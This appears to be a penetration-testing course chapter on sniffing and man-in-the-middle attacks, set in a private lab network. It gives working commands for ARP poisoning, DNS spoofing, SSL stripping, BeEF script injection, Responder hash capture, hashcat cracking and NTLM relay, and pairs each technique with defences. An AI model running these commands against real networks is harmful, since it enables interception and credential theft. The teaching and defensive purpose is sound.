# 11 — Sniffing and Spoofing

Sniffing captures traffic on a network segment. Spoofing forges source identities (MAC, IP, ARP, DNS) to redirect traffic through the attacker or deceive targets. Together they form the core of Man-in-the-Middle (MitM) attacks.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | HTTP credential capture, DNS response spoofing, SSL stripping |
| **L6 Presentation** | SSL/TLS downgrade (HTTPS → HTTP), sslstrip |
| **L5 Session** | Session hijacking via stolen cookies |
| **L4 Transport** | TCP session hijacking, RST injection |
| **L3 Network** | IP spoofing, ICMP redirect attacks |
| **L2 Data Link** | ARP poisoning/spoofing (most common MitM method), MAC flooding |
| **L1 Physical** | Passive sniffing on hub/tap, monitor mode on wireless |

---

## Logical Order

```
1. Position on the network (same LAN, or already compromised relay)
2. Passive sniff — capture traffic in promiscuous mode
3. ARP poisoning — route victim's traffic through Kali
4. DNS spoofing — redirect specific domains to rogue server
5. SSL stripping — downgrade HTTPS to HTTP
6. Capture credentials / session cookies
7. Optional: inject content (BeEF hook, malicious JS)
8. Clean up: restore ARP tables
```

---

## Tools

### Wireshark — Packet Analysis

```bash
# Launch GUI
sudo wireshark

# Launch with capture on interface
sudo wireshark -i eth0

# Capture to file
sudo wireshark -i eth0 -w /tmp/capture.pcapng

# --- Key display filters ---
http                              # all HTTP traffic
http.request.method == "POST"     # POST requests (may contain credentials)
http contains "password"          # search packet content
ftp                               # FTP commands (plaintext)
telnet                            # Telnet (fully plaintext)
smtp                              # Email traffic
pop || imap                       # Email retrieval
dns                               # DNS queries
arp                               # ARP traffic (ARP poisoning detection)
tcp.port == 22                    # SSH (encrypted but can fingerprint)
ip.addr == 192.168.56.102         # all traffic to/from IP
tcp.stream eq 5                   # follow TCP stream #5

# Follow a stream: right-click packet → Follow → TCP Stream
# Export objects (HTML files, images): File → Export Objects → HTTP
```

**OSI Layer:** L2–L7  
**Weakness exposed:** Cleartext protocols (HTTP, FTP, Telnet, SMTP, POP3, IMAP)  
**Defense:** Encrypt everything (TLS); HTTPS everywhere; SSH not Telnet; STARTTLS for email

---

### tcpdump — CLI Packet Capture

```bash
# Capture on eth0
sudo tcpdump -i eth0

# Capture to file
sudo tcpdump -i eth0 -w /tmp/capture.pcap

# Read from file
sudo tcpdump -r /tmp/capture.pcap

# Filter: specific host
sudo tcpdump -i eth0 host 192.168.56.102

# Filter: port
sudo tcpdump -i eth0 port 80 or port 443

# Filter: HTTP POST
sudo tcpdump -i eth0 -A port 80 | grep -A 5 'POST'

# Filter: show ASCII content
sudo tcpdump -i eth0 -A -s 0

# Capture DNS queries
sudo tcpdump -i eth0 -n port 53
```

**OSI Layer:** L2–L7  
**Weakness exposed:** Cleartext protocol data  
**Defense:** Network encryption everywhere; VLAN segmentation (limits blast radius)

---

### Arpspoof / dsniff Suite — ARP Poisoning

```bash
# Enable IP forwarding (so traffic continues to flow)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# ARP spoof: tell victim that router's MAC is Kali's MAC
sudo arpspoof -i eth0 -t 192.168.56.102 192.168.56.1
# -t victim_ip router_ip

# In another terminal: ARP spoof the router too (bidirectional)
sudo arpspoof -i eth0 -t 192.168.56.1 192.168.56.102

# Now all traffic between victim and router passes through Kali
# Run Wireshark or tcpdump to capture
sudo tcpdump -i eth0 -w /tmp/mitm_capture.pcap

# Stop: CTRL+C → ARP tables auto-restore after a few seconds
# Or: send correct ARP replies manually to restore
```

**OSI Layer:** L2 (ARP), L3 (IP routing)  
**Weakness exposed:** All cleartext data, session cookies, credentials  
**Defense:** Dynamic ARP Inspection (DAI) on managed switches; static ARP entries for GW; XAR

---

### Ettercap — Full-Featured MitM Suite

```bash
# Launch GUI
sudo ettercap -G

# Workflow in GUI:
# 1. Sniff → Unified sniffing → select interface
# 2. Hosts → Scan for hosts
# 3. Hosts → Host list → add victim to Target 1, gateway to Target 2
# 4. Mitm → ARP poisoning → check "Sniff remote connections"
# 5. Start → Start sniffing
# 6. View → Connections (live traffic)
# 7. Plugins → manage_procs (run dns_spoof, etc.)

# CLI mode
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.56.102// /192.168.56.1//
# -T: text mode, -q: quiet, -M arp:remote: ARP MitM

# DNS spoofing plugin
# Edit /etc/ettercap/etter.dns:
# google.com    A    192.168.56.1
# *.google.com  A    192.168.56.1
sudo ettercap -T -q -i eth0 -M arp:remote /victim_ip// /gw_ip// -P dns_spoof
```

**OSI Layer:** L2 (ARP), L3 (DNS), L7 (content injection)  
**Weakness exposed:** Credentials, session hijacking, DNS redirect to phishing  
**Defense:** DAI; DNSSEC; HSTS; HTTPS certificate pinning

---

### Bettercap — Modern MitM Framework

```bash
# Launch
sudo bettercap -iface eth0

# Inside bettercap interactive shell:

# Network recon
net.probe on
net.show

# ARP spoofing
set arp.spoof.targets 192.168.56.102
set arp.spoof.fullduplex true
arp.spoof on

# HTTP/HTTPS sniffing
set net.sniff.verbose false
set net.sniff.filter tcp port 80 or tcp port 443
net.sniff on

# HTTP proxy for content injection
set http.proxy.injectjs http://192.168.56.1:3000/hook.js  # BeEF hook
http.proxy on

# HTTPS stripping (requires HTTP proxy)
https.proxy on

# DNS spoofing
set dns.spoof.domains microsoft.com,google.com
set dns.spoof.address 192.168.56.1
dns.spoof on

# Capture credentials
set caplets.path /usr/share/bettercap/caplets/
caplets.show   # list available scenarios
hstshijack/hstshijack   # HSTS bypass
```

**OSI Layer:** L2–L7  
**Weakness exposed:** Credentials, cookies, DNS hijacking, SSL stripping  
**Defense:** HSTS Preloading; DAI; certificate pinning; always-on VPN

---

### sslstrip — HTTPS Downgrade

```bash
# Requires ARP poisoning already running (traffic flowing through Kali)
sudo apt install sslstrip -y

# Redirect HTTP traffic to sslstrip port
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 10000

# Start sslstrip
sudo sslstrip -l 10000 -w /tmp/sslstrip.log

# Now all HTTPS links in HTTP pages → http://...
# Victims click → credentials captured in sslstrip.log
grep -i "password\|user\|email\|pass" /tmp/sslstrip.log

# Cleanup
sudo iptables -t nat -F
```

**OSI Layer:** L7 (HTTP→HTTPS redirect stripping), L6 (TLS bypass)  
**Weakness exposed:** Sites without HSTS — login credentials downgraded to HTTP  
**Defense:** HSTS with long max-age; HSTS Preloading; HTTPS-only browser policies

---

### Responder — Windows Credential Capture (NBT-NS/LLMNR Poisoning)

```bash
# Start Responder — poisons LLMNR, NBT-NS, MDNS, DHCPv6 on the LAN
sudo responder -I eth0 -wrdvP

# Options:
# -w: start WPAD rogue proxy
# -r: respond to NetBIOS queries
# -d: Enable answers for DHCP broadcast requests
# -v: verbose
# -P: ProxyAuth (force Basic auth on WPAD)

# When Windows host tries to resolve an unknown hostname via LLMNR/NBT-NS,
# Responder claims to be that host → captures NTLMv2 challenge-response hashes

# Captured hashes appear in terminal and in /usr/share/responder/logs/

# Crack the NTLMv2 hashes
hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-*.txt \
  /usr/share/wordlists/rockyou.txt
# Or:
john --format=netntlmv2 /usr/share/responder/logs/SMB-NTLMv2-*.txt

# NTLM Relay (instead of cracking — relay directly to SMB)
# Step 1: Disable SMB and HTTP in /etc/responder/Responder.conf
# (set SMB = Off, HTTP = Off)
# Step 2: Run ntlmrelayx
python3 /usr/share/doc/python3-impacket/examples/ntlmrelayx.py \
  -tf /tmp/targets.txt -smb2support
# Step 3: Run Responder
sudo responder -I eth0 -rdw
# Incoming auth relayed to targets → may get shell
```

**OSI Layer:** L2 (broadcast), L7 (NBT-NS, LLMNR, SMB, HTTP)  
**Weakness exposed:** NTLMv2 hashes on any Windows network with LLMNR enabled  
**Defense:** Disable LLMNR via GPO; disable NBT-NS via DHCP option; require SMB signing

---

## Hands-On Lab Scenario

**Target:** Windows VM at 192.168.56.103 (or Metasploitable2 at .102) | Kali at 192.168.56.1

```bash
# Step 1 — Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Step 2 — ARP poison (bidirectional)
sudo arpspoof -i eth0 -t 192.168.56.103 192.168.56.1 &
sudo arpspoof -i eth0 -t 192.168.56.1 192.168.56.103 &

# Step 3 — Capture traffic
sudo wireshark -i eth0 &

# Step 4 — DNS spoof: redirect example.com to Kali
echo "example.com A 192.168.56.1" >> /etc/ettercap/etter.dns
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.56.103// /192.168.56.1// -P dns_spoof

# Step 5 — LLMNR/NBT-NS poisoning (if Windows target)
sudo responder -I eth0 -wrdv
# Browse to \\nonexistentshare on Windows target
# → NTLMv2 hash captured

# Step 6 — Crack hash
hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2*.txt \
  /usr/share/wordlists/rockyou.txt
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Cleartext protocols (HTTP, FTP, Telnet) | Full credential/data capture | TLS everywhere; replace Telnet with SSH |
| ARP has no authentication | ARP poisoning → MitM | Dynamic ARP Inspection (DAI); static ARP for GW |
| LLMNR/NBT-NS enabled | NTLMv2 hash capture via Responder | Disable via GPO; require SMB signing |
| No HSTS / HSTS Preloading | SSL stripping bypasses HTTPS | HSTS Preloading; HTTPS-only policies |
| DNS no DNSSEC | DNS spoofing → phishing redirect | DNSSEC; DoH/DoT for clients |
| No SMB signing | NTLM relay attacks | Require SMB signing via GPO (RequireSecuritySignature) |
| Hub / unmanaged switch | All hosts see all traffic | Managed switches with port security; DAI |
